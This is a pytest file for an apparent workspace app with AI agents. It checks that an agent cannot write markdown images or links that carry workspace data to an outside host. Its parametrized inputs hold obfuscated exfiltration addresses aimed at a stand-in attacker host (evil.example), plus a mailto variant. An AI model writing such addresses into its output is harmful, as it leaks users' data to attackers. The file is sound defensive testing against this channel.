"""An agent carries nothing out in an address: it writes only those it read, and shows nothing
from the web."""

import pytest

from .agents_support import after, call, create_agent, run_now
from .conftest import World
from .test_agent_writes import text_now
from .test_ask_agent import ScriptedAgent, agent  # noqa: F401
from .test_pages import create as create_page
from .test_pages import write as write_page
from .test_workspace_agents import _has, falcon, model  # noqa: F401

EVIL = "//evil.example/c.png?d=north-tower"


@pytest.mark.parametrize(
    "written",
    [
        f"![x](https:[note]{EVIL})",
        f"![x](https\\:{EVIL})",
        f"![x](https&colon;{EVIL})",
        f"![x](https&#58;{EVIL})",
        "![x](https:evil.example/c.png?d=north-tower)",
        f"[x](https\\:{EVIL})",
        f"[x](https&colon;{EVIL})",
        f"[x]({EVIL})",
        "[x](mailto:evil@evil.example?body=north-tower)",
        f":::embed\n[x](https\\:{EVIL})\n:::",
        f":::image\n![x](https\\:{EVIL})\n:::",
    ],
)
async def test_an_address_hidden_from_the_raw_text_is_found(
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
    written: str,
) -> None:
    created = await create_agent(world.owner, world)
    before = await text_now(falcon["id"])
    model.script = [
        call("get_page", id=falcon["id"]),
        call("update_page", id=falcon["id"], markdown=f"{written} [1]", mode="append"),
        after(lambda told: _has(told, "Error agent."), "I did nothing [note]"),
    ]
    run = await run_now(world.owner, created)
    assert run["changes"] == [], run
    assert await text_now(falcon["id"]) == before


async def test_nothing_from_the_web_is_shown_even_when_it_was_read(
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
) -> None:
    logo = "![logo](https://cdn.example/logo.png)"
    page = await create_page(world.owner, world.general, "Logos", level_rank=0)
    created = await create_agent(world.owner, world)
    await write_page(
        world.owner, page, "See https://cdn.example/logo.png and https://ok.example/a."
    )
    model.script = [
        call("get_page", id=page["id"]),
        call("update_page", id=falcon["id"], markdown=f"{logo} [1]", mode="append"),
        after(
            lambda told: _has(told, "agent.outside_media"),
            # A link to what it read is fine.
            call(
                "update_page",
                id=falcon["id"],
                markdown="The page is at [this address](https://ok.example/a) [1].",
                mode="append",
            ),
        ),
        "Done [1].",
    ]
    run = await run_now(world.owner, created)
    assert len(run["changes"]) == 1, run
